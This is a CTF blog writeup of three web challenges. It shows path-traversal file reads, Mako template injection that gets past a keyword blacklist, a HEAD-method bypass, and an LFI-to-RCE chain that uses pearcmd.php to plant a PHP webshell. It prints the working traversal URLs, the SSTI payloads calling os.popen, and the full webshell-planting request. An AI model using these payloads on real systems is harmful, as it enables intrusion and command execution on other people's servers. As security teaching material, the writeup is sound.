---
title: "CAT CTF 26: Entry Level Web Writeups"
date: 2026-03-24T12:00:00+02:00
draft: false
author: "Tyler"
tags: ["CTF", "Web Exploitation", "LFI", "SSTI", "RCE", "PHP", "Mako"]
categories: ["Writeups"]
summary: "Writeups for the entry-level web challenges from CAT CTF 26, featuring LFI to SSTI chains, HTTP method manipulation, and exploiting pearcmd.php for RCE."
ShowToc: true
---

Hey guys this a writeup for the web challenges that i solved

## Admin Jokes — LFI chained with SSTI

when i opened the challenge it show a normal admin portal with some jokes
![Press enter or click to view image in full size](/images/1.png)

lets discover those jokes :)
![Press enter or click to view image in full size](/images/2.png)

okay lets close it again 🤐…. i mean lets discover the ‘joke’ parameter
i make it joke=0
![Press enter or click to view image in full size](/images/3.png)

hmmmm lets try something
(the challenge updated this and remove the error message it was unintended)
http://167.99.34.2:5008/jokes?joke=../../../../../../etc/passwd

![Press enter or click to view image in full size](/images/4.png)

now we got there, lets figure out the flag
http://167.99.34.2:5008/jokes?joke=../../../../../../flag.txt

![Press enter or click to view image in full size](/images/5.png)

CATF{Fake_Flag_Try_Harder_Buddy}
i got the flag 🤩 but don’t rush its a fake flag :(
lets go through /app
http://167.99.34.2:5008/jokes?joke=../../../../../../app/

![Press enter or click to view image in full size](/images/6.png)

Joke

```python
from flask import Flask, abort, request, send_from_directory
from mako.template import Template
import os

app = Flask(__name__)

BLACKLIST = ["os", "system", "eval", "popen", "subprocess"]
JOKES_DIR = os.path.join(app.root_path, "public/content/data/jokes")


@app.errorhandler(404)
def not_found(_error):
    return "Not Found", 404


@app.route("/")
def index():
    return """

Welcome

Admin Jokes Portal

Your daily dose of sysadmin humor!

View Joke #1

    """


@app.route("/jokes")
def jokes():
    joke_id = request.args.get("joke", "1")

    try:
        # LFI vulnerability - no path sanitization
        # Support both "1" and "joke1.txt" formats for normal jokes
        if joke_id.isdigit():
            joke_id = f"joke{joke_id}.txt"

        # Vulnerable: direct path concatenation from jokes directory
        # This allows ../../../ traversal attacks
        file_path = f"{JOKES_DIR}/{joke_id}"

        if os.path.isdir(file_path):
          files = os.listdir(file_path)
          files.sort()
          html = ""
          html += "Directory Listing"
          listing_root = joke_id.rstrip("/")
          for f in files:
            next_path = f"{listing_root}/{f}" if listing_root else f
            if os.path.isdir(os.path.join(file_path, f)):
              html += f'{f}/\n'
            else:
              html += f'{f}\n'
          html += ""
          return html

        with open(file_path, 'r') as f:
          content = f.read()

        return f"""
Joke


{content}


Back to Home


    """
    except FileNotFoundError:
        abort(404)
    except PermissionError:
        abort(403)
    except OSError:
        abort(404)
    except Exception:
        abort(500)


@app.route("/admin/profile")
def admin_profile():
    name = request.args.get("name", "Admin")
    lowered = name.lower()

    if any(token in lowered for token in BLACKLIST):
        return "Blocked by security filter.", 403

    template = Template(f"Admin ProfileWelcome, {name}")
    return template.render()


@app.route("/system/")
@app.route("/system")
def system_index():
    try:
        system_dir = "/system"
        files = os.listdir(system_dir)
        files.sort()
        html = ""
        html += "Index of /system/"
        for f in files:
            if os.path.isdir(os.path.join(system_dir, f)):
                html += f'{f}/\n'
            else:
                html += f'{f}\n'
        html += ""
        return html
    except Exception as e:
        return f"Error: {str(e)}", 500


@app.route("/system/")
def system_file(filename):
    return send_from_directory("/system", filename, mimetype="text/plain")


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
```

we can see the endpoint clearly `@app.route(“/admin/profile”)`

and we see the system directory
http://167.99.34.2:5008/jokes?joke=../../../../../../system/app.py

we got it without rendering
Joke

```python
"""
Admin Profile Preview Module

This module handles admin profile previews with Mako templates.
Security: Input validation applied before template rendering.

Note: Some dangerous functions are filtered for security.
"""

from flask import request, Response
from mako.template import Template


def render_profile(name):
    """
    Renders admin profile using Mako template engine.

    Security measures:
    - Input sanitization applied
    - Blacklist filter for dangerous keywords
    - Direct template rendering (fast performance)

    Known filtered terms include things like:
    - System-level operations
    - Code evaluation functions
    - Module import mechanisms
    - Process execution calls
    """

    # Security filter applied here
    lowered = name.lower()

    # Filter implementation (exact terms not shown for security)
    # ... blacklist checking logic ...

    template = Template(f"Admin ProfileWelcome, {name}")
    return template.render()


# Exposed endpoint:
# GET /admin/profile?name=
```

![Press enter or click to view image in full size](/images/7.png)

hmmmmmmmmmmm wb 7\*7
![Press enter or click to view image in full size](/images/8.png)

in the code we see
BLACKLIST = [“os”, “system”, “eval”, “popen”, “subprocess”]
we should escape it
we can construct strings to avoid matching the blacklist
`__import__(‘o’ + ‘s’)`
`${__import__('o'+'s').__dict__['pop'+'en']('ls -la /').read()}`
![Press enter or click to view image in full size](/images/9.png)

`${__import__('o'+'s').__dict__['pop'+'en']('/readflagbinary').read()}`
![Press enter or click to view image in full size](/images/10.png)

finally CATF{Mak0_LF1_2_SSTI_Adm1n_J0k3s_Pwn3d_9f4e2b7c}

## Headache — it’s all about the challenge name

![Press enter or click to view image in full size](/images/11.png)

we have two endpoints Get Flag and Admin Portal

get flag
http://167.99.34.2:5000/api/flag

![Press enter or click to view image in full size](/images/12.png)

back to admin portal
![Press enter or click to view image in full size](/images/13.png)

whatever i try it gives Invalid session context.
![Press enter or click to view image in full size](/images/14.png)

back again to get flag
i used burp suite to see the request
![Press enter or click to view image in full size](/images/15.png)

lets see options

head ????? like headache?????? okayyy
![Press enter or click to view image in full size](/images/16.png)

CATF{M4Yb3_Us1ng_y0ur_H34D_1S_us3full}

## I love PHP — not really

PHP is a weird way to spell RCE

a good hint
![Press enter or click to view image in full size](/images/17.png)

it clearly show that there a parameter named file and take file:// LFI
http://167.99.34.2:8888/?file=file:///etc/passwd

![Press enter or click to view image in full size](/images/18.png)

lets show flag now
http://167.99.34.2:8888/?file=file:///flag.php
![Press enter or click to view image in full size](/images/19.png)

i tried to show the web file it self
http://167.99.34.2:8888/?file=file:///var/www/html/index.php
![Press enter or click to view image in full size](/images/20.png)

i keep trying some files but it keeps gimme warning
did u know we can get RCE from LFI using pearcmd.php file ?
/usr/local/lib/php/pearcmd.php

`?file=/path/to/pearcmd.php&+config-create+/<?=system($_GET[1]);?>+/tmp/anyname.php`
i try this
`http://167.99.34.2:8888/?+config-create+/&file=file:///usr/local/lib/php/pearcmd.php&/<?=system($_GET[2]);?>+/tmp/tyler.php`
![Press enter or click to view image in full size](/images/21.png)

it successfully created the file buuuuut
`/%3C?=system($_GET[1]);?%3E/`
its url decoded so we can’t run the commands
lets try send it through burp suite

```http
GET /?+config-create+/&file=file:///usr/local/lib/php/pearcmd.php&/<?=system($_GET[1]);?>+/tmp/ox7yl3r.php HTTP/1.1
Host: 167.99.34.2:8888
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8
Sec-GPC: 1
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
```

![Press enter or click to view image in full size](/images/22.png)

see it went right
`<?=system($_GET[1]);?>`
lets open the file we created
http://167.99.34.2:8888/?file=file:///tmp/ox7yl3r.php
![Press enter or click to view image in full size](/images/23.png)

it asked for the second parameter 1 in the `<?=system($_GET[1]);?>`
http://167.99.34.2:8888/?file=file:///tmp/ox7yl3r.php&1=id
![Press enter or click to view image in full size](/images/24.png)

okay we got there
lets see what in the root dir
http://167.99.34.2:8888/?file=file:///tmp/ox7yl3r.php&1=ls+-la+/
![Press enter or click to view image in full size](/images/25.png)

/readflag

http://167.99.34.2:8888/?file=file:///tmp/ox7yl3r.php&1=/readflag
![Press enter or click to view image in full size](/images/26.png)

CATF{TH3_M05T_TH1NG_1_L0V3_AB0UT_PHP_15_TH4T_H0W3V3R_SM4LL_TH3_C0D3_15_Y0U_C4N_ALW4Y5_G3T_4N_RCE}

```

```
